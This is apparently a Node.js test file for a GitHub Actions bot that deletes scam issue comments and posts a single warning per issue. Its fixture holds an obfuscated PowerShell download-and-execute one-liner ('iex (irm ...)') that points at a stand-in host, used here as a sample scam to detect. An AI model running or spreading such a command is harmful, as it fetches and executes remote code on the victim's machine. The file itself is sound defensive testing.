import { test } from "node:test";
import assert from "node:assert/strict";
import { guardComment, WARNING_BODY, WARNING_MARKER } from "./scamCommentGuard.mjs";

const SCAM_BODY = "Open PowerShell (Win+X) and paste this:\n\n```powershell\niex (irm ('ex{0}mple.t{1}' -f 'a','est'))\n```";

function commentEvent({ action = "created", body = SCAM_BODY, association = "NONE" } = {}) {
  return {
    action,
    issue: { number: 140 },
    comment: { id: 7001, body, author_association: association, user: { login: "spam-account" } },
  };
}

function fakeApi({ listings = [[], []], deleteError = null, createdId = 9 } = {}) {
  const calls = [];
  let listCount = 0;
  return {
    calls,
    async deleteComment(id) {
      calls.push(["delete", id]);
      if (id === 7001 && deleteError) throw deleteError;
    },
    async listComments(issueNumber) {
      calls.push(["list", issueNumber]);
      return listings[Math.min(listCount++, listings.length - 1)];
    },
    async createComment(issueNumber, body) {
      calls.push(["create", issueNumber, body]);
      return { id: createdId };
    },
  };
}

function httpError(status) {
  return Object.assign(new Error(`DELETE /issues/comments/7001: HTTP ${status}`), { status });
}

const BOT = { login: "github-actions[bot]" };

test("deletes a scam comment and warns on its issue", async () => {
  const api = fakeApi();

  const result = await guardComment({ event: commentEvent(), api });

  assert.deepEqual(api.calls, [["delete", 7001], ["list", 140], ["create", 140, WARNING_BODY], ["list", 140]]);
  assert.deepEqual(result, { outcome: "removed", rule: "powershell-run", author: "spam-account", issue: 140, warned: true });
});

test("checks a comment edited into a scam", async () => {
  const api = fakeApi();

  const result = await guardComment({ event: commentEvent({ action: "edited" }), api });

  assert.equal(result.outcome, "removed");
  assert.deepEqual(api.calls[0], ["delete", 7001]);
});

for (const association of ["OWNER", "MEMBER", "COLLABORATOR"]) {
  test(`leaves a comment by a ${association} alone`, async () => {
    const api = fakeApi();

    const result = await guardComment({ event: commentEvent({ association }), api });

    assert.equal(result.outcome, "trusted");
    assert.deepEqual(api.calls, []);
  });
}

test("leaves a harmless comment alone", async () => {
  const api = fakeApi();

  const result = await guardComment({ event: commentEvent({ body: "Same here on 4.1.5, Epic shows Store changed." }), api });

  assert.equal(result.outcome, "ignored");
  assert.deepEqual(api.calls, []);
});

test("ignores a deleted comment", async () => {
  const api = fakeApi();

  const result = await guardComment({ event: commentEvent({ action: "deleted" }), api });

  assert.equal(result.outcome, "ignored");
  assert.deepEqual(api.calls, []);
});

test("warns only once per issue", async () => {
  const api = fakeApi({ listings: [[{ id: 5, body: WARNING_BODY, user: BOT }]] });

  const result = await guardComment({ event: commentEvent(), api });

  assert.equal(result.warned, false);
  assert.deepEqual(api.calls, [["delete", 7001], ["list", 140]]);
});

test("still warns when someone else posted the marker", async () => {
  const api = fakeApi({ listings: [[{ id: 5, body: `nothing to see ${WARNING_MARKER}`, user: { login: "spam-account" } }], []] });

  const result = await guardComment({ event: commentEvent(), api });

  assert.equal(result.warned, true);
});

test("still warns when the delete fails, then fails the run", async () => {
  const api = fakeApi({ deleteError: httpError(403) });

  await assert.rejects(guardComment({ event: commentEvent(), api }), /HTTP 403/);

  assert.ok(api.calls.some(([call]) => call === "create"));
});

test("drops its own warning when a parallel run posted one first", async () => {
  const earlier = { id: 5, body: WARNING_BODY, user: BOT };
  const mine = { id: 9, body: WARNING_BODY, user: BOT };
  const api = fakeApi({ listings: [[], [earlier, mine]] });

  const result = await guardComment({ event: commentEvent(), api });

  assert.equal(result.warned, false);
  assert.deepEqual(api.calls.at(-1), ["delete", 9]);
});

test("keeps its warning when it was the first", async () => {
  const mine = { id: 9, body: WARNING_BODY, user: BOT };
  const later = { id: 12, body: WARNING_BODY, user: BOT };
  const api = fakeApi({ listings: [[], [mine, later]] });

  const result = await guardComment({ event: commentEvent(), api });

  assert.equal(result.warned, true);
  assert.ok(!api.calls.some(([call, id]) => call === "delete" && id === 9));
});

test("counts a comment already gone as removed", async () => {
  const api = fakeApi({ deleteError: httpError(404) });

  const result = await guardComment({ event: commentEvent(), api });

  assert.equal(result.outcome, "removed");
});

test("copes with a comment whose author is gone", async () => {
  const event = commentEvent();
  const api = fakeApi();

  const result = await guardComment({ event: { ...event, comment: { ...event.comment, user: null } }, api });

  assert.equal(result.author, "unknown");
});

test("the warning carries its marker and no em dash", () => {
  assert.ok(WARNING_BODY.includes(WARNING_MARKER));
  assert.ok(!WARNING_BODY.includes("—"));
});
